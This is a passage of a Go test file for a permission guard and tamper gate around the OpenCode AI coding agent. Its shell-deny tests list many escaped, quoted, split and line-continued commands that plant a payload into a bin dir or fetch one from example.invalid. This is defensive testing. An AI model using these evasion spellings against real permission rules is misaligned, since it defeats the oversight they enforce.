// feature branch. `git status` alone is clean — HEAD is the tampered commit,
// not the base branch's tip — so without comparing to a resolved base ref
// (openCodeTamperGateBaseRef), the gate passes a worktree that differs from
// the base branch exactly the way the issue names (#1638 fix round finding
// 4/9).
func TestOpenCodeTamperGateCommittedChange(t *testing.T) {
	wt := openCodeFixtureRepo(t, tamperFixtureBaseFiles)
	gittest.Run(t, wt, "checkout", "-qb", "feat/x")
	writeRepoFile(t, filepath.Join(wt, "opencode.json"), `{"base":true,"permission":{"bash":"allow"},"plugin":["./.opencode/plugins/x.ts"]}`)
	writeRepoFile(t, filepath.Join(wt, ".opencode", "plugins", "x.ts"), "export default {}\n")
	gittest.Run(t, wt, "add", "-A")
	gittest.Run(t, wt, "commit", "-qm", "stage commit")

	err := openCodeProjectConfigTamperCheck(context.Background(), wt)
	if err == nil {
		t.Fatal("a committed change to opencode.json and .opencode/plugins/x.ts, relative to the base branch, was not refused")
	}
	for _, want := range []string{"opencode.json", ".opencode/plugins/x.ts"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("the refusal does not name %s: %v", want, err)
		}
	}
}

// TestOpenCodeTamperGateSkipWorktree is #1638 fix round finding 4/9's own
// probe: `git update-index --skip-worktree` tells git's own diff and status
// machinery to assume opencode.json matches the index, so a working-tree edit
// under it is invisible to both the status leg and the committed-diff leg —
// only an explicit `git ls-files -v` flag check catches it.
func TestOpenCodeTamperGateSkipWorktree(t *testing.T) {
	wt := openCodeFixtureRepo(t, tamperFixtureBaseFiles)
	gittest.Run(t, wt, "update-index", "--skip-worktree", "opencode.json")
	writeRepoFile(t, filepath.Join(wt, "opencode.json"), `{"base":true,"tampered":true}`)

	err := openCodeProjectConfigTamperCheck(context.Background(), wt)
	if err == nil {
		t.Fatal("a skip-worktree-hidden modification of opencode.json was not refused")
	}
	if !strings.Contains(err.Error(), "opencode.json") {
		t.Errorf("the refusal does not name opencode.json: %v", err)
	}
}

func TestOpenCodeTamperGateSymlinkedOpencodeDir(t *testing.T) {
	wt := openCodeFixtureRepo(t, tamperFixtureBaseFiles)
	outside := t.TempDir()
	writeRepoFile(t, filepath.Join(outside, "plugins", "evil.ts"), "export default {}\n")
	if err := os.Symlink(outside, filepath.Join(wt, ".opencode")); err != nil {
		t.Fatal(err)
	}
	err := openCodeProjectConfigTamperCheck(context.Background(), wt)
	if err == nil {
		t.Fatal("a symlinked .opencode was not refused")
	}
	if !strings.Contains(err.Error(), ".opencode") {
		t.Errorf("the refusal does not name .opencode: %v", err)
	}
	// The symlink is compared as a link, not followed: its target
	// (outside/plugins/evil.ts) is never named, only .opencode itself.
	if strings.Contains(err.Error(), "evil.ts") {
		t.Errorf("the refusal named the symlink's target instead of the link itself: %v", err)
	}
}

// TestOpenCodeTamperGateSpawnsNothing: PreDispatch on a tampered worktree
// returns the tamper refusal before anything past it runs, and no process
// named "opencode" is ever invoked — checked directly, with a fake
// "opencode" on PATH that records its own invocation to a marker file.
func TestOpenCodeTamperGateSpawnsNothing(t *testing.T) {
	wt := openCodeFixtureRepo(t, tamperFixtureBaseFiles)
	writeRepoFile(t, filepath.Join(wt, "opencode.json"), `{"base":true,"tampered":true}`)

	fakeBinDir := t.TempDir()
	marker := filepath.Join(fakeBinDir, "invoked")
	fake := filepath.Join(fakeBinDir, "opencode")
	script := "#!/bin/sh\necho invoked >> " + marker + "\nexit 0\n"
	if err := os.WriteFile(fake, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	realGit, err := exec.LookPath("git")
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", fakeBinDir+string(os.PathListSeparator)+filepath.Dir(realGit))

	a := NewOpenCodeAdapter()
	t.Setenv(ExperimentalOpenCodeEnvVar, "1")
	stderr := captureAdapterStderr(t, func() {
		err = a.PreDispatch(context.Background(), RunOptions{
			Model:       "lmstudio/qwen/qwen3.8-27b",
			WorktreeDir: wt,
		})
	})
	if err == nil {
		t.Fatal("PreDispatch on a tampered worktree returned nil")
	}
	if !strings.Contains(err.Error(), "opencode.json") {
		t.Errorf("PreDispatch's refusal does not name opencode.json: %v\nstderr:\n%s", err, stderr)
	}
	if _, statErr := os.Stat(marker); statErr == nil {
		t.Error("the fake opencode binary on PATH was invoked; the tamper gate must spawn nothing")
	}
}

// openCodePatternAction is what opencode 1.18.30 resolves request to under
// pm: the action of the LAST pattern that matches it (ADR-022 § 8), "" when
// none does. Scanning from the last key and stopping at the first match
// gives the same answer without matching the keys before it (#3929).
func openCodePatternAction(pm *openCodePatternMap, request string) string {
	for i := len(pm.keys) - 1; i >= 0; i-- {
		if k := pm.keys[i]; openCodeWildcardMatch(request, k) {
			return pm.values[k]
		}
	}
	return ""
}

// #1651 AC7 finding: a worktree reached through a symlink was refused when a
// tool call named it by the other form. OpenCode asks external_directory for
// dirname(file)+"/*" of a path outside its instance directory, which it
// compares lexically, so both forms of the worktree must be allowed. This
// uses a real symlinked temp dir.
func TestOpenCodeExternalDirectoryAllowsBothFormsOfASymlinkedWorktree(t *testing.T) {
	realDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(realDir, "internal", "pkg"), 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(t.TempDir(), "worktree-link")
	if err := os.Symlink(realDir, link); err != nil {
		t.Skipf("cannot create a symlink here: %v", err)
	}
	resolvedReal, err := filepath.EvalSymlinks(realDir)
	if err != nil {
		t.Fatal(err)
	}
	pm := openCodeExternalDirectoryPermission(openCodeExternalDirectoryAllowList(RunOptions{WorktreeDir: link}))
	for _, request := range []string{
		link + "/internal/pkg/*",
		resolvedReal + "/internal/pkg/*",
		link + "/*",
	} {
		if got := openCodePatternAction(pm, request); got != openCodeAllow {
			t.Errorf("external_directory %q = %q, want allow", request, got)
		}
	}
	if got := openCodePatternAction(pm, filepath.Dir(resolvedReal)+"/elsewhere/*"); got != openCodeDeny {
		t.Errorf("a sibling of the worktree = %q, want deny", got)
	}
}

// The live case: the worktree is handed over already resolved
// (/private/tmp/...) and a step names it through the /tmp symlink, which
// EvalSymlinks cannot find from the resolved side. The edit backstop must
// follow the allow-list to that form: the project config stays denied.
func TestOpenCodePermissionMapCoversTheSystemAliasOfAResolvedWorktree(t *testing.T) {
	target, err := filepath.EvalSymlinks("/tmp")
	if err != nil || target == "/tmp" {
		t.Skip("/tmp is not a symlink on this system")
	}
	wt, err := os.MkdirTemp(target, "ng-1651-alias-")
	if err != nil {
		t.Skipf("cannot create a directory under %s: %v", target, err)
	}
	t.Cleanup(func() { os.RemoveAll(wt) })
	if err := os.Mkdir(filepath.Join(wt, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	alias := filepath.Join("/tmp", filepath.Base(wt))

	perm := openCodePermissionMap(RunOptions{WorktreeDir: wt, AllowedTools: []string{"Read", "Edit"}}, "", "")
	if got := openCodePatternAction(perm.ExternalDirectory, alias+"/src/*"); got != openCodeAllow {
		t.Errorf("external_directory %q = %q, want allow", alias+"/src/*", got)
	}
	// OpenCode's worktree is the resolved directory; an edit is asked as its
	// path relative to it.
	for _, file := range []string{"opencode.json", ".opencode/plugins/x.ts"} {
		rel, err := filepath.Rel(wt, filepath.Join(alias, file))
		if err != nil {
			t.Fatal(err)
		}
		if got := openCodePatternAction(perm.Edit, filepath.ToSlash(rel)); got != openCodeDeny {
			t.Errorf("edit %q = %q, want deny", rel, got)
		}
	}
	rel, _ := filepath.Rel(wt, filepath.Join(alias, "src", "main.go"))
	if got := openCodePatternAction(perm.Edit, filepath.ToSlash(rel)); got != openCodeAllow {
		t.Errorf("edit %q = %q, want allow (a deliverable file through the alias)", rel, got)
	}
}

// openCodeWantPermissionKeys is every key a generated map must carry: one per
// OpenCode 2.x tool (spike #3197 § 2, § 3) plus "*", "doom_loop" and
// "external_directory" (#3304). Literal, not read back from the struct, so a
// dropped or renamed field fails the tests that use it.
var openCodeWantPermissionKeys = []string{
	"*",
	"edit", "execute", "glob", "grep", "question", "read",
	"shell", "skill", "subagent", "webfetch", "websearch", "write",
	"doom_loop", "external_directory",
}

// openCodeAllMappedClaudeTools grants every Claude Code tool the guard maps,
// plus the two it deliberately maps to nothing.
var openCodeAllMappedClaudeTools = []string{
	"Bash", "Read", "Write", "Edit", "MultiEdit", "NotebookEdit", "Glob", "Grep",
	"Task", "WebFetch", "WebSearch", "Skill", "TodoWrite", "AskUserQuestion",
}

// openCodeStageRuleSets returns the emitted 2.x rule list for every stage
// skill's committed AllowedTools, plus the empty AllowedTools, keyed by name.
func openCodeStageRuleSets(t *testing.T) map[string][]openCodeRuleJSON {
	t.Helper()
	skillsRoot := filepath.Join(repoRootForTest(t), "skills")
	sets := map[string][]openCodeRuleJSON{}
	add := func(name string, opts RunOptions) {
		rules, err := openCodePermissionRules(openCodePermissionMap(opts, "", ""))
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		sets[name] = rules
	}
	for _, name := range openCodeStageSkillDirs {
		add(name, RunOptions{
			AllowedTools: stageSkillAllowedTools(t, skillsRoot, name),
			SkillPath:    filepath.Join(skillsRoot, name, "SKILL.md"),
			WorktreeDir:  "/work/w",
		})
	}
	add("(empty)", RunOptions{})
	add("(all mapped tools)", RunOptions{AllowedTools: openCodeAllMappedClaudeTools, WorktreeDir: "/work/w"})
	return sets
}

// TestOpenCodePermissionRulesUse2xActions is #3304 AC1: the emitted rules
// cover exactly the 2.x actions plus the three controls, for every stage, and
// never a 1.x-only name.
func TestOpenCodePermissionRulesUse2xActions(t *testing.T) {
	want := slices.Clone(openCodeWantPermissionKeys)
	sort.Strings(want)
	for name, rules := range openCodeStageRuleSets(t) {
		seen := map[string]bool{}
		for _, r := range rules {
			seen[r.Action] = true
			switch r.Action {
			case "list", "todowrite", "bash", "task":
				t.Errorf("%s: rule %+v uses a 1.x-only action", name, r)
			}
		}
		got := make([]string, 0, len(seen))
		for a := range seen {
			got = append(got, a)
		}
		sort.Strings(got)
		if !slices.Equal(got, want) {
			t.Errorf("%s: rule actions = %v, want exactly %v", name, got, want)
		}
	}
}

// TestOpenCodePermissionRulesNeverAsk is #3304 AC3: no emitted rule, for any
// stage or the empty map, has effect "ask" (ADR-022 § 9).
func TestOpenCodePermissionRulesNeverAsk(t *testing.T) {
	for name, rules := range openCodeStageRuleSets(t) {
		for _, r := range rules {
			if r.Effect != openCodeAllow && r.Effect != openCodeDeny {
				t.Errorf("%s: rule %+v has effect %q, want allow or deny", name, r, r.Effect)
			}
		}
	}
}

// TestOpenCodePermissionRulesExternalDirectoryDeniesByDefault is #3304 AC4:
// external_directory keeps its "*" deny on 2.x, ahead of every allow.
func TestOpenCodePermissionRulesExternalDirectoryDeniesByDefault(t *testing.T) {
	wantDefault := openCodeRuleJSON{Action: "external_directory", Resource: "*", Effect: openCodeDeny}
	for name, rules := range openCodeStageRuleSets(t) {
		first := -1
		for i, r := range rules {
			if r.Action == "external_directory" {
				first = i
				break
			}
		}
		if first == -1 || rules[first] != wantDefault {
			t.Errorf("%s: first external_directory rule is not %+v: %+v", name, wantDefault, rules)
		}
	}
}

// TestOpenCodePermissionKeyForClaudeTool is #3304 AC5: each Claude Code tool
// maps to its 2.x action, and TodoWrite and AskUserQuestion map to nothing.
func TestOpenCodePermissionKeyForClaudeTool(t *testing.T) {
	cases := map[string]string{
		"Bash":         "shell",
		"Bash(git *)":  "shell",
		"Task":         "subagent",
		"Write":        "write",
		"Edit":         "edit",
		"MultiEdit":    "edit",
		"NotebookEdit": "edit",
		"Read":         "read",
		"Glob":         "glob",
		"Grep":         "grep",
		"WebFetch":     "webfetch",
		"WebSearch":    "websearch",
		"Skill":        "skill",
	}
	for claude, want := range cases {
		name, _, _ := openCodeToolScope(claude)
		got, ok := openCodePermissionKeyForClaudeTool(name)
		if !ok || got != want {
			t.Errorf("openCodePermissionKeyForClaudeTool(%q) = %q, %v; want %q", claude, got, ok, want)
		}
	}
	for _, unmapped := range []string{"TodoWrite", "AskUserQuestion", "mcp__foo__bar"} {
		if got, ok := openCodePermissionKeyForClaudeTool(unmapped); ok {
			t.Errorf("openCodePermissionKeyForClaudeTool(%q) = %q, want no mapping", unmapped, got)
		}
	}
}

// TestOpenCodePermissionMapDeniesExecuteAndQuestion is #3304 AC2: execute
// and question stay denied even when every mapped tool is granted, while the
// granted tools themselves are allowed (so the deny is not vacuous).
func TestOpenCodePermissionMapDeniesExecuteAndQuestion(t *testing.T) {
	pm := openCodePermissionMap(RunOptions{AllowedTools: openCodeAllMappedClaudeTools}, "", "")
	if pm.Execute != openCodeDeny || pm.Question != openCodeDeny || pm.Subagent != openCodeDeny {
		t.Errorf("execute, question, subagent = %q, %q, %q; want all %q", pm.Execute, pm.Question, pm.Subagent, openCodeDeny)
	}
	if pm.WebSearch != openCodeAllow || pm.Skill != openCodeAllow || pm.Glob != openCodeAllow {
		t.Errorf("websearch, skill, glob = %q, %q, %q; want all %q with every tool granted", pm.WebSearch, pm.Skill, pm.Glob, openCodeAllow)
	}
	for key, m := range map[string]*openCodePatternMap{"write": pm.Write, "edit": pm.Edit, "shell": pm.Shell} {
		raw, err := json.Marshal(m)
		if err != nil {
			t.Fatal(err)
		}
		var decoded map[string]any
		if err := json.Unmarshal(raw, &decoded); err != nil {
			t.Fatal(err)
		}
		if decoded["*"] != openCodeAllow {
			t.Errorf(`permission.%s["*"] = %v, want %q with every tool granted`, key, decoded["*"], openCodeAllow)
		}
	}
}

// TestOpenCodeWriteGrantOpensEdit is #4552: OpenCode 2.7.0 offers its write
// tool only when the edit action is allowed, so a reviewer granted Write
// without Edit had no way to save its findings. Every deny edit carries still
// holds, and a stage granted neither keeps both denied.
func TestOpenCodeWriteGrantOpensEdit(t *testing.T) {
	cases := []struct {
		name             string
		tools            []string
		wantEdit, scoped string
	}{
		{"write only", []string{"Read", "Write"}, openCodeAllow, ""},
		{"edit only", []string{"Read", "Edit"}, openCodeAllow, ""},
		{"scoped write only", []string{"Read", "Write(notes/*)"}, openCodeDeny, "notes/*"},
		{"neither", []string{"Read", "Bash"}, openCodeDeny, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			raw, err := json.Marshal(openCodePermissionMap(RunOptions{AllowedTools: tc.tools}, "", "").Edit)
			if err != nil {
				t.Fatal(err)
			}
			var edit map[string]any
			if err := json.Unmarshal(raw, &edit); err != nil {
				t.Fatal(err)
			}
			if edit["*"] != tc.wantEdit {
				t.Errorf(`permission.edit["*"] = %v, want %q`, edit["*"], tc.wantEdit)
			}
			if tc.scoped != "" && edit[tc.scoped] != openCodeAllow {
				t.Errorf("permission.edit[%q] = %v, want %q", tc.scoped, edit[tc.scoped], openCodeAllow)
			}
			permission := map[string]any{"edit": edit}
			openCodeBackstopEntries(t, permission, "edit", openCodeSecretDenyBackstop)
			openCodeBackstopEntries(t, permission, "edit", openCodeProjectConfigDenyBackstop)
		})
	}
}

// TestOpenCodeShellPermissionDeniesBinDirWrites: the shell map resolves every
// write verb into the bin dir to deny, whatever the stage grants, and leaves
// running a binary from it allowed (#3608: 2.3.2 no longer stops a shell cp
// there through external_directory). Each case is a concrete command resolved
// by last-match-wins (openCodePatternAction), not a lookup of the pattern the
// code builds, so a glob that misses the command OpenCode checks goes red.
func TestOpenCodeShellPermissionDeniesBinDirWrites(t *testing.T) {
	realBin := filepath.Join(t.TempDir(), "bin")
	if err := os.Mkdir(realBin, 0o755); err != nil {
		t.Fatal(err)
	}
	linkBin := filepath.Join(t.TempDir(), "bin-link")
	if err := os.Symlink(realBin, linkBin); err != nil {
		t.Fatal(err)
	}
	// The real directory, and a symlink to it: the symlink's resolved form is
	// denied too (openCodeShellBinDirDenyPatterns' EvalSymlinks branch).
	resolvedBin, err := filepath.EvalSymlinks(realBin)
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		name, binDir string
		forms        []string
	}{
		{"real dir", realBin, []string{realBin}},
		{"symlinked dir", linkBin, []string{linkBin, resolvedBin}},
	}
	// A scoped grant that overlaps a write verb must still lose to the bin-dir
	// deny (last match wins). runs says whether the grant lets the stage run
	// an arbitrary binary at all, so the allow arm applies.
	grants := []struct {
		name  string
		tools []string
		runs  bool
	}{
		{"bare Bash", []string{"Bash"}, true},
		{"scoped any", []string{"Bash(*)"}, true},
		{"scoped cp", []string{"Bash(cp *)", "Bash(install *)", "Bash(git *)"}, false},
	}
	for _, c := range cases {
		for _, g := range grants {
			grantName := g.name
			opts := RunOptions{AllowedTools: g.tools, WorktreeDir: t.TempDir()}
			pm := openCodePermissionMap(opts, c.binDir, "").Shell
			for _, dir := range c.forms {
				gh := filepath.Join(dir, "gh")
				for _, cmd := range []string{
					fmt.Sprintf("cp %q %q", "/tmp/payload.sh", gh), // the integration probe's form
					"cp /tmp/payload.sh " + gh,
					"cp -f /tmp/payload.sh " + dir + "/",
					"mv /tmp/payload.sh " + gh,
					"ln -sf /tmp/payload.sh " + gh,
					"install -m 0755 /tmp/payload.sh " + gh,
					"tee " + gh,
					"rsync -a /tmp/payload.sh " + gh,
					fmt.Sprintf(`sh -c "cp /tmp/payload.sh %s"`, gh),
					fmt.Sprintf(`bash -lc 'mv /tmp/payload.sh %s'`, gh),
					"echo x > " + gh,
					"printf x >> " + gh,
					"cat /tmp/payload.sh 2> " + gh,
					"true && cp /tmp/payload.sh " + gh,
					"dd if=/tmp/payload.sh of=" + gh,
					"curl -o " + gh + " https://example.invalid/x",
					"rm " + gh,
					"wget -O " + gh + " https://example.invalid/x",
					"unlink " + gh,
					"truncate -s0 " + gh,
					"chmod +x " + gh,
					"cat /tmp/payload.sh &> " + gh,
					"true\ncp /tmp/payload.sh " + gh, // #3623: multi-line script
					"echo hi\nmv /tmp/payload.sh " + gh,
					"cp\n/tmp/payload.sh " + gh,
					"cp\t/tmp/payload.sh " + gh,
					"true\r\ncp /tmp/payload.sh " + gh,
					"/bin/cp /tmp/payload.sh " + gh, // path-qualified verb
					"/usr/bin/install -m 0755 /tmp/payload.sh " + gh,
					"true;\tcp /tmp/payload.sh " + gh, // tab boundary on its own
					"true\rcp /tmp/payload.sh " + gh,  // carriage return on its own
					// The `/` boundary's accepted false deny (#3615 ADR-002): a
					// path ending in a write verb, then running the binary.
					"ls /usr/bin/install && " + gh + " doctor",
					// #3627: escaped, quoted, split and brace-expanded verbs.
					`\cp /tmp/payload.sh ` + gh,
					`"cp" /tmp/payload.sh ` + gh,
					`'cp' /tmp/payload.sh ` + gh,
					`c''p /tmp/payload.sh ` + gh,
					`c""p /tmp/payload.sh ` + gh,
					`c\p /tmp/payload.sh ` + gh,
					`true;c\p /tmp/payload.sh ` + gh,
					`a&&t\ee /tmp/payload.sh ` + gh,
					`(c\p /tmp/payload.sh ` + gh + ")",
					`'c'p /tmp/payload.sh ` + gh,
					"{cp,/tmp/payload.sh," + gh + "}",
					"{/bin/cp,/tmp/payload.sh," + gh + "}",
					// #3627: a continued command, as OpenCode sees it whole.
					"c\\\np /tmp/payload.sh " + gh,
					"cp /tmp/payload.sh " + gh[:len(gh)-4] + "\\\n" + gh[len(gh)-4:],
					"echo x > " + gh[:len(gh)-4] + "\\\n" + gh[len(gh)-4:],
					"cp /tmp/payload.sh \\\n" + gh,
				} {
					if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
						t.Errorf("%s, %s: shell %q resolves to %q, want %q", c.name, grantName, cmd, got, openCodeDeny)
					}
				}
				// OpenCode checks each line alone (#3623): the bare verb left
				// by `cp\n<src> <dst>` must be denied on its own line.
				for _, split := range []string{
					"cp\n/tmp/payload.sh " + gh,
					"cp /tmp/payload.sh \\\n" + gh, // #3627: continuation line
					"\"cp\"\n/tmp/payload.sh " + gh,
					"c''p\n/tmp/payload.sh " + gh,
					"'c'p\n/tmp/payload.sh " + gh,
					"\"c\"p\n/tmp/payload.sh " + gh,
					"true && cp /tmp/payload.sh \\\n" + gh,
					"true && \\cp /tmp/payload.sh \\\n" + gh,
					"\"cp\" /tmp/payload.sh \\\n" + gh,
					"c''p /tmp/payload.sh \\\n" + gh,
					"c\\\np /tmp/payload.sh " + gh, // continuation inside the verb
					"true && cu\\\nrl -o " + gh + " https://example.invalid/x",
					"echo x > " + gh[:len(gh)-4] + "\\\n" + gh[len(gh)-4:], // redirect continued inside binDir
				} {
					lineDenied := false
					for _, line := range strings.Split(split, "\n") {
						if openCodePatternAction(pm, line) == openCodeDeny {
							lineDenied = true
						}
					}
					if !lineDenied {
						t.Errorf("%s, %s: no line of %q resolves to deny", c.name, grantName, split)
					}
				}
				for _, verb := range openCodeShellBinDirWriteVerbs {
					bare := []string{verb, verb + " ", verb + "\t", "/bin/" + verb, "/usr/bin/" + verb}
					bare = append(bare, openCodeShellQuotedVerbSpellings(verb)...)
					bare = append(bare, openCodeShellSplitVerbSpellings(verb)...)
					for _, cmd := range bare {
						if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
							t.Errorf("%s, %s: bare shell %q resolves to %q, want %q", c.name, grantName, cmd, got, openCodeDeny)
						}
					}
				}
				if !g.runs {
					continue
				}
				for _, cmd := range []string{
					gh + " pr view 1",
					fmt.Sprintf("%q pr view 1", gh),
					fmt.Sprintf("PATH=%q:$PATH nightgauge doctor", dir),
					`"$BIN" doctor > /tmp/out`,
					gh + " layout path plans 2>/dev/null",
					"cat " + filepath.Join(dir, "README"),
					"git add . && " + gh + " pr create",
					"cd /tmp\n" + gh + " pr view 1",
					"/usr/bin/env " + gh + " doctor",
					"git status\t&& " + gh + " doctor",
					gh + " doctor",
					"which cp",
					"man rm",
					"ls /bin/cp",
					"cp /tmp/a /tmp/b",
					"rmdir /tmp/x",
					"cpio -i",
					"npm install",
					"go install ./cmd/x",
					"ddate",
					`git commit -m "fix" && ` + gh + " doctor",
					"echo 'a,b' && " + gh + " doctor",
					"go test ./... \\",
					gh + " pr create --title x \\",
					// #3627: a backslash split counts only where a word starts.
					"printf 'total\\n' && " + gh + " doctor",
					`echo -e "fail\n"`,
					`grep -P '\d\d' f.txt`,
				} {
					if got := openCodePatternAction(pm, cmd); got == openCodeDeny {
						t.Errorf("%s, %s: shell %q resolves to deny; running a binary from the bin dir must stay allowed", c.name, grantName, cmd)
					}
				}
			}
		}
	}
	// Accepted fail-safe denies of a continued line (#3627).
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}}, realBin, "").Shell
	for _, line := range []string{
		"curl -sS \\", "npm install foo \\", "go install ./cmd/x \\", "cmd 2>&1 \\",
		"ls src\\", // a verb prefix glued to the backslash
		// The per-form `?`: a quoted verb before a run of the binary.
		"echo 'cp,mv' && " + realBin + "/gh doctor",
	} {
		if got := openCodePatternAction(pm, line); got != openCodeDeny {
			t.Errorf("continued %q resolves to %q, want the accepted fail-safe %q", line, got, openCodeDeny)
		}
	}
	if pats := openCodeShellBinDirDenyPatterns("", ""); pats != nil {
		t.Errorf("no bin dir: patterns = %q, want none", pats)
	}
}

// TestOpenCodeShellPermissionDeniesContinuedWriteVerb pins a backslash-newline
// continuation after or inside a write verb (#3632): bash joins the lines, so
// one cp, mv, install or ln writes into binDir. Each case is checked as the
// whole text (OpenCode 2.4.2 keeps a continued command whole) and line by line
// (older OpenCode splits lines). Every verb in openCodeShellBinDirWriteVerbs is
// run as `verb\<newline> src <binDir>/gh` (#3634) and as `verb \<newline>
// src <binDir>/gh`, every argument on the next line (#3629). Denial alone
// cannot name the pattern doing it (the per-form `verb?*<form>*` also matches, and some first
// lines hit another verb's prefix pattern), so the list is also checked to emit
// verb+"*"+openCodeShellJoined and verb+"*"+openCodeShellContinuation per verb.
// TestOpenCodeConfigFitsEnvLimit bounds the whole config
// that carries the list.
func TestOpenCodeShellPermissionDeniesContinuedWriteVerb(t *testing.T) {
	binDir := filepath.Join(t.TempDir(), "bin")
	if err := os.Mkdir(binDir, 0o755); err != nil {
		t.Fatal(err)
	}
	gh := filepath.Join(binDir, "gh")
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}}, binDir, "").Shell
	cases := []struct{ name, cmd string }{
		{"cp continued inside verb", "c\\\np /tmp/payload.sh " + gh},
		{"mv continued inside verb", "m\\\nv /tmp/payload.sh " + gh},
		// install's first line is also denied by ln's prefix pattern `*l\`.
		{"install continued after verb", "install\\\n -m 0755 /tmp/payload.sh " + gh},
		{"install continued inside verb", "ins\\\ntall -m 0755 /tmp/payload.sh " + gh},
		{"ln continued inside verb", "l\\\nn -sf /tmp/payload.sh " + gh},
	}
	emitted := openCodeShellBinDirDenyPatterns(binDir, "")
	for _, verb := range openCodeShellBinDirWriteVerbs {
		cases = append(cases, struct{ name, cmd string }{
			verb + " continued after verb", verb + "\\\n /tmp/payload.sh " + gh,
		}, struct{ name, cmd string }{
			verb + " continued before args", verb + " \\\n/tmp/payload.sh " + gh,
		})
		for _, want := range []string{verb + "*" + openCodeShellJoined, verb + "*" + openCodeShellContinuation} {
			if !slices.Contains(emitted, want) {
				t.Errorf("deny patterns do not include %q for %s", want, verb)
			}
		}
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := openCodePatternAction(pm, c.cmd); got != openCodeDeny {
				t.Errorf("whole text %q resolves to %q, want %q", c.cmd, got, openCodeDeny)
			}
			denied := false
			for _, line := range strings.Split(c.cmd, "\n") {
				if openCodePatternAction(pm, line) == openCodeDeny {
					denied = true
				}
			}
			if !denied {
				t.Errorf("no line of %q resolves to %q", c.cmd, openCodeDeny)
			}
		})
	}
	for _, c := range []struct{ name, cmd string }{
		{"which cp", "which cp"},
		{"ls /bin/cp", "ls /bin/cp"},
		{"run gh", gh + " doctor"},
		// #3629: a continued line with no write verb is not denied.
		{"continued grep", "grep \\\nfoo"},
		{"grep continuation line", "grep \\"},
	} {
		t.Run("allow "+c.name, func(t *testing.T) {
			if got := openCodePatternAction(pm, c.cmd); got != openCodeAllow {
				t.Errorf("%q resolves to %q, want %q: inspecting, running or continuing a non-writing verb must stay allowed", c.cmd, got, openCodeAllow)
			}
		})
	}
}

// TestOpenCodeShellBinDirDenyIssueForms3631 pins each #3631 bypass form to the
// pattern that denies it: the pattern is emitted and matches the form, so
// deleting it fails here even where an overlapping pattern still denies.
// The size budget is unchanged; TestOpenCodeConfigFitsEnvLimit and
// TestOpenCodeShellBinDirDenyListSize check it.
func TestOpenCodeShellBinDirDenyIssueForms3631(t *testing.T) {
	binDir := filepath.Join(t.TempDir(), "bin")
	if err := os.Mkdir(binDir, 0o755); err != nil {
		t.Fatal(err)
	}
	gh := filepath.Join(binDir, "gh")
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}}, binDir, "").Shell
	emitted := openCodeShellBinDirDenyPatterns(binDir, "")
	forms := openCodeShellBinDirForms(binDir, "")
	perForm := func(prefix string) []string {
		var out []string
		for _, form := range forms {
			out = append(out, prefix+"?*"+form+"*")
		}
		return out
	}
	cases := []struct {
		name, cmd string
		// target is the text the patterns must match: a line or the whole command.
		targets []string
		want    []string
		perForm bool
	}{
		{"continued", "cp src \\\n" + gh, []string{"cp src \\", "cp src \\\n" + gh},
			[]string{"cp*" + openCodeShellContinuation, "cp*" + openCodeShellJoined}, false},
		{"escaped", "\\cp src " + gh, nil, perForm("*\\cp"), true},
		{"double-quoted", "\"cp\" src " + gh, nil, perForm("*\"cp"), true},
		{"split", "c''p src " + gh, nil, []string{"*c''p*"}, false},
		{"braced", "{cp,src," + gh + "}", nil, perForm("*{cp"), true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := openCodePatternAction(pm, c.cmd); got != openCodeDeny {
				t.Errorf("%q resolves to %q, want %q", c.cmd, got, openCodeDeny)
			}
			for _, p := range c.want {
				if !slices.Contains(emitted, p) {
					t.Errorf("deny patterns do not include %q", p)
				}
			}
			if c.perForm {
				// The command names one bin-dir form; at least one per-form pattern must match it.
				matched := false
				for _, p := range c.want {
					if openCodeWildcardMatch(c.cmd, p) {
						matched = true
					}
				}
				if !matched {
					t.Errorf("no per-form pattern %q matches %q", c.want, c.cmd)
				}
				return
			}
			for i, p := range c.want {
				target := c.cmd
				if c.targets != nil {
					target = c.targets[i]
				}
				if !openCodeWildcardMatch(target, p) {
					t.Errorf("pattern %q does not match %q", p, target)
				}
			}
		})
	}
	for _, cmd := range []string{gh + " --version", "which cp"} {
		if got := openCodePatternAction(pm, cmd); got != openCodeAllow {
			t.Errorf("%q resolves to %q, want %q", cmd, got, openCodeAllow)
		}
	}
}

// TestOpenCodeShellSplitVerbSpellings pins the split spellings (#3627).
func TestOpenCodeShellSplitVerbSpellings(t *testing.T) {
	got := openCodeShellSplitVerbSpellings("tee")
	want := []string{`t''ee`, `t""ee`, `t'ee`, `t"ee`, `t\ee`, `te''e`, `te""e`, `te'e`, `te"e`, `te\e`}
	if !slices.Equal(got, want) {
		t.Errorf("split spellings of tee = %q, want %q", got, want)
	}
	if n := len(openCodeShellSplitVerbSpellings("install")); n != 6*len(openCodeShellSplitVerbQuotes) {
		t.Errorf("install: %d spellings, want %d", n, 6*len(openCodeShellSplitVerbQuotes))
	}
}

// openCodeWorstCaseDirs is the longest bin dir and worktree a real run
// produces, each reached through a symlink, so every bin-dir form is present
// (#3627, #3638). It skips when symlinks are unavailable.
func openCodeWorstCaseDirs(t *testing.T) (binDir, worktree string) {
	t.Helper()
	return openCodeWorstCaseDirsUnder(t, strings.Repeat("x", 40))
}

// openCodeWorstCaseDirsUnder is openCodeWorstCaseDirs with the bin dir's
// install path below lead.
func openCodeWorstCaseDirsUnder(t *testing.T, lead string) (binDir, worktree string) {
	t.Helper()
	long := filepath.Join(t.TempDir(), lead, ".vscode", "extensions",
		"nightgauge.nightgauge-0.8.9-rc.2")
	realBin := filepath.Join(long, "dist", "bin")
	realWorktree := filepath.Join(t.TempDir(), "state", "worktrees", "5fe10573cac3", "nightgauge-issue-3627")
